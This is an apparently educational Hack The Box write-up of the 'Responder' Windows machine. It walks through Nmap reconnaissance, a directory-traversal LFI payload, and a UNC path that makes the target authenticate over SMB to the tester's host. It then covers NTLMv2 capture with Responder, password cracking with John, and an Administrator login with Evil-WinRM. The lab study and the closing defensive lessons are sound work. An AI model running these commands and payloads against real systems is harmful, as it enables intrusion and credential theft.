
# Hack The Box — Responder

Windows Penetration Testing: LFI, Remote SMB File Inclusion, NTLMv2 Capture and WinRM

Information| Details
Platform| Hack The Box
Machine| Responder
Target OS| Windows
Difficulty| Not Really Easy
Initial Services| HTTP (80), WSMan (5985)
Main Vulnerabilities / Techniques| LFI, RFI, NTLMv2 capture
Tools| Nmap, Responder, John the Ripper, Evil-WinRM

---

## 1. Introduction

The Hack The Box Responder machine focuses on exploiting file inclusion functionality in a Windows-hosted web application and demonstrating how remote resource access can trigger Windows authentication.

The objective was to enumerate the target, identify and confirm local and remote file inclusion behaviour, capture NTLMv2 authentication event using Responder, recover the associated password with John the Ripper, and establish a remote session using Evil-WinRM.

This machine provided practical exposure to web application vulnerabilities, Windows file access, NTLM authentication, password cracking, and Windows remote administration.

The important part of this exercise was understanding how the different stages connected to one another.

## 2. Initial Reconnaissance — Nmap

Objective

Identify the target's exposed ports and running services to understand its attack surface.

Action

I started by scanning the target IP address:

sudo nmap -T4 -A -p- <TARGET-IP>

Why this step matters

Before attempting exploitation, I needed to understand what services were exposed by the target.

Port scanning helps identify potential entry points and provides information that guides subsequent enumeration.

I used "-p-" to scan all TCP ports instead of limiting the scan to Nmap's default selection of common ports.

Understanding the command

Option| Purpose
"sudo"| Runs Nmap with elevated privileges.
"-T4"| Uses a faster scanning timing template.
"-A"| Enables OS detection, version detection, default scripts and traceroute.
"-p-"| Scans all TCP ports.

Results

The scan revealed two important open ports:

Port| Service| Description
80/tcp| HTTP| Web application
5985/tcp| WSMan| Windows Remote Management over HTTP

Analysis

Port 80 indicated that a web application was hosted on the target. This became my initial point of investigation because web applications can expose vulnerabilities through their functionality and input parameters.

Port 5985 was also worth noting. At this stage, I did not know exactly how it would be useful, but I recorded it for further investigation.

Connection to the next step: Since HTTP was available, I moved to the browser to inspect the web application and identify possible weaknesses.

Screenshot 1 — Initial reconnaissance

![Nmap Scan](Screenshots/nmap-scan1.png)

![Nmap Scan](Screenshots/Nmap-scan2.png)

---

## 3. Web Application Enumeration

Objective

Explore the web application and identify functionality that could expose an attack surface.

Action

I opened the target IP address in my browser.

The website appeared to be an online shopping platform where different products were displayed.

While exploring the application, I noticed a language-selection feature.

When I changed the language, I observed that the URL changed to something similar to:

http://<TARGET-IP>/index.php?page=French.html

Why this observation matters

The "page" parameter caught my attention because its value changed when I selected a different language.

This suggested that the application might be using the parameter to determine which page or language file to load.

Parameters that control file loading are worth investigating because unsafe handling of user-supplied paths can introduce file inclusion vulnerabilities.

I did not automatically assume that the parameter was vulnerable. Instead, I identified it as a potential attack surface that needed to be tested.

Connection to the next step: Having identified a parameter that appeared to control file loading, I decided to test whether I could make the application load a file from outside its intended directory.

Screenshot 2 — Website overview

[INSERT SCREENSHOT: Shopping website showing the language-selection feature]

Screenshot 3 — Identifying the page parameter

[INSERT SCREENSHOT: URL showing "page=French.html"]

---

### 4. First Test — Confirming Local File Inclusion (LFI)

Objective

Determine whether the application could be manipulated into reading files from the Windows machine's local filesystem.

Action

Since the target was a Windows machine, I selected the Windows hosts file as my test file.

I replaced the original language filename with a directory traversal payload:

../../../../../Windows/System32/Drivers/etc/hosts

The resulting URL followed this structure:

http://<TARGET-IP>/index.php?page=../../../../../Windows/System32/Drivers/etc/hosts

Why I selected this file

The Windows hosts file is a known system file that is normally readable by ordinary processes.

It was a suitable test because I could recognize its contents if the application successfully returned the file.

I wanted to establish whether the application was actually reading a local file rather than simply returning an error or displaying unexpected content.

Understanding the payload

The "../" sequence represents directory traversal.

Each occurrence attempts to move one directory level upwards.

By repeating it, I attempted to escape the application's intended directory and reach the Windows filesystem.

The target file was:

Windows/System32/Drivers/etc/hosts

Result

The application returned the contents of the Windows hosts file in the browser.

This confirmed that the application could be manipulated into reading a local file through the "page" parameter.

<badge color="success">LFI confirmed</badge>

Why this result matters

This established that the application was not properly restricting the file paths supplied through the parameter.

Local File Inclusion can expose sensitive files and information from a server's filesystem.

However, reading a local file was not the end goal of this particular machine.

The lab also involved obtaining authentication material from the Windows machine. This made it necessary to investigate whether the file inclusion functionality could access a resource hosted on another machine.

Connection to the next step: After confirming local file inclusion, I proceeded to test remote resource access using a path pointing to my Kali machine.

Screenshot 4 — Successful LFI test

[INSERT SCREENSHOT: Browser displaying the contents of the Windows hosts file]

---

## 5. Second Test — Remote File Inclusion 

Objective

Determine whether the vulnerable parameter could also be used to make the Windows application access a resource hosted on another machine.

Action

I removed the previous local filesystem path and supplied a remote path pointing to my Kali machine.

The path followed this general structure:

//<MY_IP>/random_file.txt

This represented a remote network resource rather than a file stored on the Windows server itself.

Why I performed this test

After confirming LFI, I wanted to investigate whether the application could access resources outside the target machine.

The distinction was important:

- In the first test, I supplied a path to a file stored on the target Windows machine.
- In the second test, I supplied a path pointing to a resource on my Kali machine.

The second test was intended to make the Windows server initiate a connection to my machine.

This is the remote inclusion/resource-access stage of the exercise.

Understanding the UNC connection

Windows supports network paths that allow applications and users to access remote resources.

A typical UNC path follows this structure:

\\SERVER\SHARE\RESOURCE

When a Windows application attempts to access an SMB resource, the system may initiate SMB authentication with the remote server.

In this lab, the remote path pointed towards my Kali machine, where I could run Responder to observe the resulting authentication attempt.

Why this matters

The important security implication was that the vulnerable application could cause the Windows server to communicate with an external resource.

That communication could expose authentication material, depending on the protocol and authentication configuration.

This provided the connection between the file inclusion vulnerability and the credential-capture stage.

Connection to the next step: Since the Windows server could be made to access a remote network resource, I needed to prepare a listener on Kali Linux to receive the resulting authentication attempt. I chose Responder for this purpose.

Screenshot 5 — Remote path supplied through the page parameter

[INSERT SCREENSHOT: Browser showing the modified URL with your Kali IP and test resource]

---

## 6. Preparing Responder

Objective

Prepare Kali Linux to receive and capture the authentication attempt generated by the Windows server.

### 6.1 Identify the Kali VPN interface

I first identified the network interfaces on my Kali machine:

ip -br addr

I located the "tun0" interface, which was associated with my Hack The Box VPN connection.

Why this matters

Responder must listen on an interface through which it can receive traffic from the target.

Since the target was accessible through the HTB VPN, using the VPN interface was important.

Listening on an unrelated interface could prevent the authentication attempt from reaching Responder.


### 6.2 Start Responder

I started Responder on the identified interface:

sudo responder -I tun0

Why I used Responder

Responder is a network security tool that can respond to certain name-resolution requests and capture authentication attempts.

For this exercise, I used it to receive the SMB authentication exchange initiated when the Windows application attempted to access the remote network resource.

I kept the Responder terminal running while preparing to trigger the remote access from the browser.

Screenshot 7 — Responder listening on tun0

[INSERT SCREENSHOT: Responder running successfully]

---

## 7. Triggering and Capturing NTLMv2 Authentication

Objective

Trigger the Windows server's SMB authentication attempt and capture the resulting authentication material.

Action

With Responder already running, I returned to the vulnerable web application and loaded the URL containing the remote resource path pointing to my Kali machine.

Why I did this

The objective was to make the Windows server attempt to access a resource hosted by my Kali machine.

When a Windows machine accesses an SMB resource, it may attempt to authenticate to the remote server.

Since Responder was listening on the correct interface, it could receive the authentication exchange.

Result

Responder successfully captured an authentication attempt from the target.

The output revealed information including:

- The IP address of the client.
- The username associated with the authentication attempt.
- The authentication mechanism.
- The captured challenge-response material.

The username displayed was:

RESPONDER\Administrator

The authentication type was:

NTLMv2-SSP

Understanding the authentication

It is important to distinguish between SMB and NTLMv2.

SMB (Server Message Block) is the network protocol used for accessing shared resources.

NTLMv2 is an authentication mechanism that can be used during an SMB connection.

In this exercise, the Windows server attempted SMB access and the authentication exchange exposed NTLMv2 challenge-response material.

Responder captured that material.

A typical output resembles:

[SMB] NTLMv2-SSP Client   : <TARGET-IP>
[SMB] NTLMv2-SSP Username : RESPONDER\Administrator
[SMB] NTLMv2-SSP Hash     : Administrator::RESPONDER:...

Why this result matters

The captured value was not the Administrator's plaintext password.

It was a NetNTLMv2 challenge-response that could potentially be used in an offline password-cracking attempt.

This was a significant stage because I had moved from identifying a web application vulnerability to obtaining authentication material associated with a Windows account.

Connection to the next step: Responder had captured the authentication material and saved it to its logs directory. My next objective was to locate that file and use John the Ripper to attempt password recovery.

Screenshot 8 — Successful NTLMv2 capture

[INSERT SCREENSHOT: Responder output showing the client IP, Administrator username and NTLMv2-SSP capture]

---

## 8. Locating the Captured Authentication Material

Objective

Find the saved authentication capture so that it could be supplied to a password-cracking tool.

Action

I navigated to Responder's logs directory:

cd /usr/share/responder/logs/

Then I listed the files:

ls -lah

I located the file containing the captured SMB NTLMv2 response.

Why this matters

The output displayed in Responder's terminal confirmed that the authentication capture had succeeded.

However, I needed the saved capture in a file to perform offline password cracking.

Locating the log also helped me understand how Responder stores the information it collects.

Connection to the next step: Once I located the captured authentication material, I could provide it to John the Ripper and attempt to recover the original password.

Screenshot 9 — Captured hash file

[INSERT SCREENSHOT: Responder logs directory showing the captured hash file]

---

## 9. Password Recovery — John the Ripper

Objective

Attempt to recover the plaintext password associated with the captured NetNTLMv2 challenge-response.

Action

I used John the Ripper with the RockYou wordlist:

john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt <CAPTURED-HASH-FILE>

Understanding the command

Argument| Purpose
"john"| Starts John the Ripper.
"--format=netntlmv2"| Specifies the NetNTLMv2 format.
"--wordlist="| Specifies the dictionary to use.
"rockyou.txt"| Supplies candidate passwords.
"<CAPTURED-HASH-FILE>"| Contains the captured authentication material.

Why I used John the Ripper

The captured challenge-response was not the actual password.

I needed a tool that could test candidate passwords against the captured authentication material.

John the Ripper supports NetNTLMv2 and provides dictionary-based password-cracking functionality.

The RockYou wordlist contains commonly used passwords and was suitable for this lab exercise.

Result

John the Ripper successfully recovered the password associated with the captured account.

Why this matters

This demonstrated the security implications of weak passwords.

Even though the captured material was not a plaintext password, it could be tested offline against candidate passwords.

This also showed why strong, unique passwords are important in Windows environments.

Connection to the next step: With the credentials recovered, I now needed to identify an available remote administration service that would allow me to authenticate to the Windows machine.

I returned to the original Nmap results and investigated port 5985.

Screenshot 10 — John the Ripper result

[INSERT SCREENSHOT: John showing successful password recovery. Redact the recovered password.]

---

## 10. Understanding WSMan and Windows Remote Management

Objective

Identify how to use the recovered credentials to establish remote access to the Windows machine.

Initial observation

During the initial Nmap scan, I had identified:

5985/tcp open  wsman

At first, I did not understand what WSMan meant or how it could help me.

I considered SSH, but SSH was not among the services identified during my scan.

Instead of assuming that SSH was available, I investigated the service running on port 5985.

Research and understanding

I learned that WSMan stands for Web Services-Management.

Windows Remote Management (WinRM) implements this management functionality in Windows.

WinRM allows administrators to manage Windows systems remotely.

The standard HTTP WinRM listener commonly uses TCP port 5985.

Why this discovery matters

This was where my initial reconnaissance became useful again.

I had already identified an exposed remote management service, and I now had credentials that could potentially authenticate to it.

The remaining requirement was a tool capable of communicating with WinRM from Kali Linux.

After researching my options, I identified Evil-WinRM.

Connection to the next step: Since WinRM was available and I had recovered credentials, I used Evil-WinRM to attempt remote authentication.

---

## 11. Remote Access — Evil-WinRM

Objective

Use the recovered Administrator credentials to establish a remote PowerShell session.

Action

I executed:

evil-winrm -i <TARGET-IP> -u Administrator -p '<RECOVERED-PASSWORD>'

Understanding the command

Argument| Purpose
"evil-winrm"| Starts the Evil-WinRM client.
"-i"| Specifies the target IP address.
"-u"| Specifies the username.
"-p"| Specifies the password.

Why I used Evil-WinRM

Evil-WinRM is a command-line tool used to interact with Windows systems through WinRM.

Since port 5985 was open and I had recovered valid credentials, it was an appropriate method for attempting remote access.

This stage connected the results of my earlier work:

- Reconnaissance identified WinRM.
- Remote SMB authentication exposed challenge-response material.
- John the Ripper recovered the password.
- Evil-WinRM allowed me to use those credentials for remote authentication.

Result

The connection was successful.

I obtained a remote PowerShell session on the Windows machine.

This confirmed that the recovered credentials were valid for remote authentication through WinRM.

Screenshot 11 — Successful Evil-WinRM session

[INSERT SCREENSHOT: Evil-WinRM connection showing successful authentication]

---

## 12. Post-Exploitation and Flag Retrieval

Objective

Verify the remote session and locate the required Hack The Box flags.

After obtaining the remote PowerShell session, I explored the Windows filesystem.

I used standard Windows commands to understand the machine and inspect its files.

Commands used

Identify the current user:

whoami

Display the hostname:

hostname

List files and directories:

dir

Read a file:

type <filename>

Why these commands matter

"whoami" helped confirm the identity of the account operating the remote session.

"hostname" identified the system I had accessed.

"dir" allowed me to inspect the filesystem and identify relevant files.

"type" allowed me to read the contents of files, including the required flags.

Result

I successfully located and retrieved the required flags, completing the machine.

Screenshot 12 — Flag retrieval

[INSERT SCREENSHOT: Successful flag retrieval. Redact any sensitive information you do not want to publish.]

---

## 13. Complete Attack Chain

The following diagram summarizes the two file inclusion tests and the subsequent credential-based access.

                  NMAP RECONNAISSANCE
                          |
                          v
                  Discover HTTP and
                     WSMan Services
                          |
                          v
                 WEB APPLICATION REVIEW
                          |
                          v
                 Identify page Parameter
                          |
              +-----------+-----------+
              |                       |
              v                       v
        LOCAL FILE TEST         REMOTE RESOURCE TEST
              |                       |
              v                       v
       Windows hosts file       Kali SMB/UNC path
              |                       |
              v                       v
        Confirm LFI             Trigger SMB Access
                                      |
                                      v
                               NTLMv2 Aut

## 14. Security Implications and Defensive Lessons

1. Restrict local and remote file inclusion

Applications should not directly trust user-controlled file paths.

Developers should use strict allowlists for permitted files, validate input, and implement appropriate path restrictions.

2. Restrict outbound SMB connections

Windows servers should not unnecessarily initiate SMB connections to untrusted systems.

Outbound firewall rules and network segmentation can reduce the risk of exposing authentication material.

3. Reduce NTLM exposure

Organizations should minimize NTLM usage where possible and implement appropriate authentication protections.

4. Enforce strong passwords

Captured challenge-response material can be vulnerable to offline password guessing when weak passwords are used.

Strong, unique passwords and multi-factor authentication help reduce the impact of credential exposure.

5. Secure remote management

WinRM should be restricted to authorized management systems and monitored for suspicious authentication attempts.

## 15. Personal Reflection — What I Learned

One of the biggest challenges I faced during this machine was identifying where to test for file inclusion.

Initially, I knew the machine involved a file inclusion vulnerability, but I did not immediately recognize which part of the web application could be responsible.

After exploring the website, I noticed that changing the language modified the page parameter in the URL.

That observation gave me a direction to investigate.

I first tested the parameter using a Windows system file. Seeing the contents of the hosts file in the browser confirmed that local file inclusion was possible.

However, I did not stop there. I wanted to understand how the vulnerability could be used to interact with a resource outside the target machine.

I then tested a remote network path pointing to my Kali machine. This triggered an authentication attempt that Responder successfully captured.

This was particularly interesting because it helped me understand the relationship between file inclusion, SMB resource access, and Windows NTLMv2 authentication.

Another learning moment was understanding why port 5985 mattered.

Initially, I did not know what WSMan represented. After researching the service, I understood that it was associated with Windows Remote Management and that Evil-WinRM could be used to establish a remote session.

The biggest lesson from this machine was that penetration testing involves more than memorizing commands or knowing how to operate tools.

It requires observation, logical reasoning, research, and the ability to connect information gathered at different stages of an assessment.

I did not immediately know every step. I encountered challenges, investigated them, tested my assumptions, and gradually understood the attack path.

With more practice, I want to become better at identifying these opportunities independently rather than relying on hints.

## 16. Conclusion

The Hack The Box Responder machine provided practical experience with file inclusion vulnerabilities and Windows authentication exposure.

The assessment involved two separate file inclusion tests:

Local File Inclusion, confirmed by retrieving the Windows hosts file.

Remote SMB resource access through the vulnerable file-loading parameter, which triggered an outbound authentication attempt.

Responder captured the resulting NTLMv2 challenge-response material. John the Ripper was then used to recover the associated password, and Evil-WinRM provided remote access through the exposed WinRM service.

The machine strengthened my understanding of:

Network reconnaissance.

Web application enumeration.

Local and remote file inclusion concepts.

Windows UNC paths and SMB.

NTLMv2 challenge-response authentication.

Credential capture and offline password cracking.

Windows Remote Management.

Remote access using Evil-WinRM.

Lab status: Pwned.

Disclaimer: This write-up documents activity performed in an authorized Hack The Box environment for educational purposes
